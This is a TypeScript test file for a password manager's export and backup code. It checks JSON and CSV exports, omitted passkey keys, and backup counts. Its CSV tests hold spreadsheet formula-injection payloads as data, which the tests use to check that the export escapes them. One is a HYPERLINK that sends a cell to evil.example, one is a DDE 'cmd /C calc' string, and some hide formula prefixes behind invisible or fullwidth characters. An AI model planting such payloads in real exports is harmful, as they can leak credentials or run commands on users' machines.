import type { ItemPayload } from "@relocker/crypto";
import { describe, expect, it } from "vitest";

import { backupFill, changedSince, describeCounts, exportCoverage, exportJson, exportLoginsCsv } from "../src/lib/backup.js";
import type { VaultItem } from "../src/lib/vault-client.js";

function item(id: string, collection: VaultItem["collection"], payload: ItemPayload | null): VaultItem {
  return { id, collection, rowVersion: 1, createdAt: "2026-01-01T00:00:00Z", updatedAt: "2026-02-01T00:00:00Z", payload };
}

const items = [
  item("l1", "logins", {
    v: 1, type: "login", title: 'Bank, "main"', favorite: false, archived: false,
    hosts: [{ host: "bank.example", match: "domain" }], username: "me", password: "p,a\"ss\nword", totpSeed: "JBSWY3DPEHPK3PXP", notes: "line one\nline two"
  }),
  item("p1", "passkeys", {
    v: 1, type: "passkey", title: "site", favorite: false, archived: false, rpId: "example.com", credentialId: "AQID",
    userHandle: "BAUG", userName: "me", userDisplayName: "Me", publicKeyCose: "pQE", privateKeyPkcs8: "PRIVATE-KEY-BYTES", algorithm: "ES256"
  }),
  item("n1", "vault", { v: 1, type: "note", title: "Note", favorite: false, archived: false, notes: "kept" }),
  item("bad", "logins", null)
];

describe("unencrypted exports", () => {
  it("export every readable item as JSON, leaving out passkey private keys", () => {
    const exported = JSON.parse(exportJson(items, new Date("2026-11-26T12:00:00Z")));
    expect(exported).toMatchObject({ format: "relocker-export", version: 1, exportedAt: "2026-11-26T12:00:00.000Z" });
    expect(exported.items.map((entry: { id: string }) => entry.id)).toEqual(["l1", "p1", "n1"]);
    expect(exported.items[1]).toMatchObject({ rpId: "example.com", privateKeyOmitted: true });
    expect(JSON.stringify(exported)).not.toContain("PRIVATE-KEY-BYTES");
    expect(exported.items[0].password).toBe('p,a"ss\nword');
  });

  it("export logins as CSV with exact values, quoting what needs it", () => {
    expect(exportLoginsCsv(items)).toBe(
      'name,url,username,password,totp,note\r\n"Bank, ""main""",https://bank.example/,me,"p,a""ss\nword",JBSWY3DPEHPK3PXP,"line one\nline two"\r\n'
    );
  });

  it("export logins as CSV with no cell a spreadsheet would run as a formula", () => {
    const login = (title: string, username: string, password: string, notes?: string) =>
      item(title, "logins", { v: 1, type: "login", title, favorite: false, archived: false, hosts: [], username, password, ...(notes ? { notes } : {}) });
    const csv = exportLoginsCsv([
      login('=HYPERLINK("https://evil.example/?"&D2,"Click to verify")', "+1 555 0100", "-starts-with-minus", "@SUM(1+1)*cmd|' /C calc'!A0"),
      login("\tTab", "\rReturn", "plain", "a=b stays")
    ]);
    expect(csv.split("\r\n")).toEqual([
      "name,url,username,password,totp,note",
      `"'=HYPERLINK(""https://evil.example/?""&D2,""Click to verify"")",,'+1 555 0100,'-starts-with-minus,,'@SUM(1+1)*cmd|' /C calc'!A0`,
      // The carriage return still needs quotes; the apostrophe goes inside them.
      `'\tTab,,"'\rReturn",plain,,a=b stays`,
      ""
    ]);
    // Every cell, parsed back, starts with something a spreadsheet takes as text.
    for (const cell of csv.split(/,|\r\n/u)) {
      expect(cell.replace(/^"/u, "")).not.toMatch(/^[=+\-@\t\r]/u);
    }
  });

  it("escapes formula prefixes hidden behind whitespace, controls or fullwidth characters", () => {
    const login = (title: string) => item(title, "logins", {
      v: 1, type: "login", title, favorite: false, archived: false, hosts: [], username: "", password: "sensitive"
    });
    const csv = exportLoginsCsv([
      login("  =HYPERLINK(\"https://evil.example\")"),
      login("\n+SUM(1,1)"),
      login("＝SUM(1,1)"),
      login("\u200b@SUM(1,1)")
    ]);
    expect(csv).toContain(`"'  =HYPERLINK(""https://evil.example"")"`);
    expect(csv).toContain(`"'\n+SUM(1,1)"`);
    expect(csv).toContain(`"'＝SUM(1,1)"`);
    expect(csv).toContain(`"'\u200b@SUM(1,1)"`);
  });

  it("say in the file what it leaves out, and how old the copy it was made from is", () => {
    const exported = JSON.parse(exportJson(items, new Date("2026-11-26T12:00:00Z"), "2026-11-26T11:59:58.000Z"));
    expect(exported.omitted).toEqual({ passkeyPrivateKeys: 1, unreadableItems: 1 });
    expect(exported.syncedAt).toBe("2026-11-26T11:59:58.000Z");
    expect(exported.note).toContain("not a complete copy");
    expect(JSON.parse(exportJson(items)).syncedAt).toBeNull();
  });

  it("count what each format has and what it doesn't", () => {
    expect(exportCoverage(items, "json")).toEqual({ counts: { logins: 1, passkeys: 1, vault: 1 }, omitted: { passkeys: 1, unreadable: 1, otherKinds: 0 } });
    expect(exportCoverage(items, "csv")).toEqual({ counts: { logins: 1 }, omitted: { passkeys: 1, unreadable: 1, otherKinds: 1 } });
    // The Mac service's items are never in this tab's hands; one that is isn't exported or counted.
    expect(exportCoverage([item("a1", "agent", null)], "json")).toEqual({ counts: {}, omitted: { passkeys: 0, unreadable: 0, otherKinds: 0 } });
  });

  it("tell how full one backup is by whichever limit is nearer", () => {
    const limits = { items: 10_000, bytes: 16 * 1024 * 1024 };
    expect(backupFill({ items: 5_000, bytes: 0, limits })).toBe(0.5);
    expect(backupFill({ items: 10, bytes: 14 * 1024 * 1024, limits })).toBe(0.875);
    expect(backupFill({ items: 10_001, bytes: 0, limits })).toBeGreaterThan(1);
  });

  it("count what a vault has gained since a backup was made", () => {
    const backed = (id: string, rowVersion: number) => ({ id, collection: "logins" as const, rowVersion, ciphertext: "", createdAt: "", updatedAt: "" });
    const contents = { items: [backed("l1", 1), backed("p1", 1), backed("n1", 2), backed("gone", 1)] };
    expect(changedSince(contents, items)).toBe(1);
    expect(changedSince({ items: [backed("l1", 1)] }, [{ ...items[0]!, rowVersion: 2 }])).toBe(1);
    expect(changedSince({ items: [backed("l1", 1)] }, [items[0]!])).toBe(0);
  });

  it("describe what a backup holds", () => {
    expect(describeCounts({ logins: 2, vault: 1, agent: 1 })).toBe("2 logins, 1 API key, certificate or note, 1 Mac service item");
    expect(describeCounts({})).toBe("no items");
  });
});
